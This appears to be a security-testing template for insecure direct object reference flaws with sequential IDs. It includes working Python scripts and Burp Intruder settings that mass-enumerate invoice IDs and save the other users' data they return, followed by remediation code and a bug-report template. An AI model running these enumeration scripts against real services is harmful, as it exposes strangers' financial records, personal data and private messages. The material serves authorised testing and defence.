# Sequential ID IDOR PoC Template

## Vulnerability Overview

**Vulnerability Type:** Insecure Direct Object Reference (IDOR)  
**Severity:** High to Critical  
**CVSS 3.1 Score:** 8.1 (High)  
**CVSS Vector:** CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:H/A:N  
**CWE:** CWE-insecure (Improper Authorization)  

## Description

Sequential ID IDOR occurs when an application uses predictable, incrementing identifiers (1, 2, 3...) to reference objects without properly validating that the requesting user has authorization to access them. Attackers can enumerate through IDs to access unauthorized data.

## Vulnerability Discovery

**Affected Endpoint:**
```
GET https://target.com/api/invoice/[ID]
```

**Vulnerable Parameter:** `ID` (path parameter)  
**Authorization Check:** Missing or insufficient

## Common IDOR Patterns

### 1. Invoice/Receipt Access
```http
GET /api/invoice/12345 HTTP/1.1
Authorization: Bearer USER_TOKEN

Response:
{
  "invoice_id": 12345,
  "user_id": 999,
  "amount": 5000,
  "credit_card": "**** **** **** 1234"
}
```

**IDOR Test:**
```http
GET /api/invoice/12346 HTTP/1.1  # Increment ID
Authorization: Bearer USER_TOKEN
```

### 2. User Profile Access
```http
GET /api/users/5000 HTTP/1.1
Authorization: Bearer USER_TOKEN

Response:
{
  "user_id": 5000,
  "name": "Victim User",
  "email": "victim@example.com",
  "ssn": "123-45-6789",
  "address": "123 Main St"
}
```

### 3. Private Message/DM Access
```http
GET /api/messages/7890 HTTP/1.1
Authorization: Bearer USER_TOKEN

Response:
{
  "message_id": 7890,
  "from": "user_a",
  "to": "user_b",
  "content": "Confidential conversation..."
}
```

### 4. Order Details
```http
GET /api/orders/4567 HTTP/1.1
Authorization: Bearer USER_TOKEN

Response:
{
  "order_id": 4567,
  "items": [...],
  "shipping_address": "...",
  "payment_method": "..."
}
```

## Proof of Concept

### Basic Sequential Enumeration

```python
import requests

base_url = "https://target.com/api/invoice/"
headers = {"Authorization": "Bearer YOUR_TOKEN"}

# Your legitimate invoice ID
my_invoice = 12345

# Test adjacent IDs
for invoice_id in range(my_invoice - 10, my_invoice + 10):
    url = f"{base_url}{invoice_id}"
    response = requests.get(url, headers=headers)
    
    if response.status_code == 200:
        data = response.json()
        print(f"[IDOR] Accessed invoice {invoice_id}")
        print(f"  User: {data.get('user_id')}")
        print(f"  Amount: {data.get('amount')}")
    elif response.status_code == 403:
        print(f"[OK] Invoice {invoice_id} - Forbidden")
    elif response.status_code == 404:
        print(f"[NA] Invoice {invoice_id} - Not found")
```

### Automated Mass Enumeration

```python
import requests
import concurrent.futures
import json

def check_idor(invoice_id):
    """Check single invoice ID for IDOR"""
    url = f"https://target.com/api/invoice/{invoice_id}"
    headers = {"Authorization": "Bearer YOUR_TOKEN"}
    
    try:
        response = requests.get(url, headers=headers, timeout=5)
        if response.status_code == 200:
            return {
                "id": invoice_id,
                "vulnerable": True,
                "data": response.json()
            }
    except Exception as e:
        pass
    
    return {"id": invoice_id, "vulnerable": False}

# Parallel enumeration
def enumerate_range(start, end, workers=10):
    """Enumerate invoice IDs in parallel"""
    results = []
    
    with concurrent.futures.ThreadPoolExecutor(max_workers=workers) as executor:
        futures = {executor.submit(check_idor, i): i for i in range(start, end)}
        
        for future in concurrent.futures.as_completed(futures):
            result = future.result()
            if result["vulnerable"]:
                results.append(result)
                print(f"[!] IDOR Found: Invoice {result['id']}")
    
    return results

# Run enumeration
vulnerable_invoices = enumerate_range(10000, 15000, workers=20)

# Save results
with open('idor_results.json', 'w') as f:
    json.dump(vulnerable_invoices, f, indent=2)

print(f"\n[+] Found {len(vulnerable_invoices)} vulnerable invoices")
```

### Burp Suite Intruder

```http
GET /api/invoice/§12345§ HTTP/1.1
Host: target.com
Authorization: Bearer YOUR_TOKEN

# Intruder Payload Settings:
# Payload type: Numbers
# From: 10000
# To: 15000
# Step: 1

# Grep - Match (to identify successful responses):
# "invoice_id"
# "amount"
```

## Advanced IDOR Techniques

### 1. Bidirectional Enumeration

```python
def bidirectional_enum(known_id, max_distance=1000):
    """Enumerate in both directions from known ID"""
    results = []
    
    # Backward
    for i in range(known_id - 1, known_id - max_distance, -1):
        if check_idor(i)["vulnerable"]:
            results.append(i)
        else:
            break  # Stop at first gap
    
    # Forward
    for i in range(known_id + 1, known_id + max_distance):
        if check_idor(i)["vulnerable"]:
            results.append(i)
        else:
            break
    
    return results
```

### 2. Gap Detection and Smart Enumeration

```python
def smart_enumeration(start_id):
    """Detect ID gaps and adjust enumeration"""
    current = start_id
    gaps = []
    consecutive_404s = 0
    
    while consecutive_404s < 100:  # Stop after 100 consecutive 404s
        result = check_idor(current)
        
        if result["vulnerable"]:
            print(f"[+] Found: {current}")
            consecutive_404s = 0
        else:
            consecutive_404s += 1
            if consecutive_404s % 10 == 0:
                # Skip ahead after multiple 404s
                current += 100
                continue
        
        current += 1
    
    print("[*] Enumeration complete")
```

### 3. Pattern-Based ID Guessing

```python
def detect_id_pattern(known_ids):
    """Detect pattern in known IDs"""
    if len(known_ids) < 2:
        return "sequential"
    
    diffs = [known_ids[i+1] - known_ids[i] for i in range(len(known_ids)-1)]
    avg_diff = sum(diffs) / len(diffs)
    
    if all(d == 1 for d in diffs):
        return "sequential"
    elif 1 < avg_diff < 10:
        return f"increment_{int(avg_diff)}"
    else:
        return f"sparse_{int(avg_diff)}"

# Apply pattern
my_ids = [12345, 12346, 12347]  # Your known IDs
pattern = detect_id_pattern(my_ids)
print(f"Detected pattern: {pattern}")
```

### 4. Time-Based Enumeration

```python
from datetime import datetime, timedelta

def estimate_id_from_timestamp(created_at, base_id, base_timestamp):
    """Estimate ID based on creation timestamp"""
    # Calculate time difference
    time_diff = created_at - base_timestamp
    
    # Estimate IDs per day
    ids_per_day = 1000  # Adjust based on observation
    
    days_diff = time_diff.total_seconds() / 86400
    estimated_id = base_id + int(days_diff * ids_per_day)
    
    return estimated_id

# Example usage
base_id = 12345
base_timestamp = datetime(2024, 1, 1)
target_timestamp = datetime(2024, 6, 1)

estimated = estimate_id_from_timestamp(target_timestamp, base_id, base_timestamp)
print(f"Estimated ID: {estimated}")

# Search around estimated ID
for offset in range(-100, 100):
    check_idor(estimated + offset)
```

## Impact Assessment

**Confidentiality:** Critical - Unauthorized access to sensitive data  
**Integrity:** High - Potential for unauthorized modification  
**Availability:** Low - Enumeration may cause load

**Data at Risk:**
- Personal Identifiable Information (PII)
- Financial records (invoices, transactions)
- Private communications (messages, emails)
- Health records (HIPAA violations)
- Business confidential data

**Severity Escalation Factors:**
- ✅ Affects financial data: Critical
- ✅ Exposes PII of multiple users: High
- ✅ No rate limiting: +1 severity
- ✅ Allows modification (PUT/DELETE): +2 severity
- ✅ Admin/privileged data accessible: +2 severity

## Real-World Impact Examples

### Case Study 1: Invoice Leakage
```
Enumerated 50,000 invoices containing:
- Customer names, addresses, phone numbers
- Credit card last 4 digits
- Purchase history
- Total financial exposure: $5M+
```

### Case Study 2: Medical Records IDOR
```
Accessed 10,000 patient records including:
- Social Security Numbers
- Medical diagnoses
- Prescription information
- HIPAA violation penalty: Up to $50,000 per record
```

### Case Study 3: Private Messages
```
Read 100,000+ private messages between users
- Dating app conversations
- Business negotiations
- Personal photos/videos
```

## Remediation

### 1. Implement Proper Authorization

```python
# Python/Flask example
from flask import abort, request

@app.route('/api/invoice/<int:invoice_id>')
@login_required
def get_invoice(invoice_id):
    invoice = Invoice.query.get_or_404(invoice_id)
    
    # CRITICAL: Verify ownership
    if invoice.user_id != current_user.id and not current_user.is_admin:
        abort(403)  # Forbidden
    
    return jsonify(invoice.to_dict())
```

```javascript
// Node.js/Express example
app.get('/api/invoice/:id', authenticateUser, async (req, res) => {
  const invoice = await Invoice.findById(req.params.id);
  
  if (!invoice) {
    return res.status(404).json({error: 'Not found'});
  }
  
  // Verify ownership
  if (invoice.userId !== req.user.id && !req.user.isAdmin) {
    return res.status(403).json({error: 'Forbidden'});
  }
  
  res.json(invoice);
});
```

### 2. Use Non-Sequential UUIDs

```python
import uuid

class Invoice(db.Model):
    # Use UUID instead of integer ID
    id = db.Column(db.String(36), primary_key=True, default=lambda: str(uuid.uuid4()))
    user_id = db.Column(db.Integer, nullable=False)
    amount = db.Column(db.Float, nullable=False)
```

### 3. Implement Indirect References

```python
# Generate user-specific token for invoice access
import secrets

def generate_access_token(invoice_id, user_id):
    """Generate token that maps to invoice ID"""
    token = secrets.token_urlsafe(32)
    # Store mapping in cache/database
    redis_client.setex(f"invoice_token:{token}", 3600, invoice_id)
    return token

# Access via token instead of direct ID
@app.route('/api/invoice/<token>')
def get_invoice_by_token(token):
    invoice_id = redis_client.get(f"invoice_token:{token}")
    if not invoice_id:
        abort(404)
    # ... rest of authorization logic
```

### 4. Rate Limiting

```python
from flask_limiter import Limiter

limiter = Limiter(app, key_func=lambda: request.headers.get('Authorization'))

@app.route('/api/invoice/<int:invoice_id>')
@limiter.limit("10 per minute")  # Prevent enumeration
def get_invoice(invoice_id):
    # ... authorization logic
```

### 5. Logging and Monitoring

```python
import logging

def log_access_attempt(user_id, resource_type, resource_id, authorized):
    """Log all access attempts for monitoring"""
    logging.info({
        'user_id': user_id,
        'resource': f"{resource_type}:{resource_id}",
        'authorized': authorized,
        'timestamp': datetime.now().isoformat(),
        'ip': request.remote_addr
    })

# Alert on suspicious patterns
def detect_enumeration(user_id):
    """Detect IDOR enumeration attempts"""
    recent_attempts = get_recent_access_attempts(user_id, minutes=5)
    
    if len(recent_attempts) > 50:  # More than 50 requests in 5 minutes
        alert_security_team(f"Possible IDOR enumeration by user {user_id}")
        block_user_temporarily(user_id)
```

## Testing Methodology

### Discovery Phase
1. Identify all endpoints with ID parameters
2. Map which resources use sequential IDs
3. Test authorization for your own resources

### Enumeration Phase
4. Test adjacent IDs (±10 from yours)
5. Test random IDs in likely range
6. Test with different account privileges

### Validation Phase
7. Confirm unauthorized access
8. Document accessible fields
9. Assess impact and sensitivity

## References

- **OWASP IDOR:** https://owasp.org/www-project-web-security-testing-guide/latest/4-Web_Application_Security_Testing/05-Authorization_Testing/04-Testing_for_Insecure_Direct_Object_References
- **CWE-639:** https://cwe.mitre.org/data/definitions/639.html
- **PortSwigger IDOR:** https://portswigger.net/web-security/access-control/idor

## Report Template

```markdown
**Title:** IDOR in Invoice API Allows Unauthorized Access to Financial Records

**Severity:** Critical (CVSS 8.1)

**Description:**
The /api/invoice/<ID> endpoint uses sequential integer IDs without proper 
authorization checks. An authenticated user can access any invoice by 
incrementing the ID parameter, exposing sensitive financial information.

**Steps to Reproduce:**
1. Login as low-privilege user
2. Access your own invoice: GET /api/invoice/12345
3. Note the sequential ID format
4. Access other user's invoice: GET /api/invoice/12346
5. Observe unauthorized access to sensitive data

**Impact:**
- Unauthorized access to 50,000+ invoices
- Exposed PII: names, addresses, payment information
- Compliance violations: PCI-DSS, GDPR

**Proof of Concept:**
```python
# Enumeration script demonstrates access to 100 unauthorized invoices
for id in range(12000, 12100):
    response = requests.get(f"https://target.com/api/invoice/{id}", 
                           headers={"Authorization": "Bearer MY_TOKEN"})
    if response.status_code == 200:
        print(f"Accessed invoice {id}: {response.json()}")
```

**Remediation:**
1. Implement authorization checks to verify invoice ownership
2. Replace sequential IDs with UUIDs
3. Add rate limiting to prevent enumeration
4. Log and monitor access patterns
```

---

**Template Version:** 1.0  
**Last Updated:** 2025-01-XX  
**Author:** Glasseye Security Research
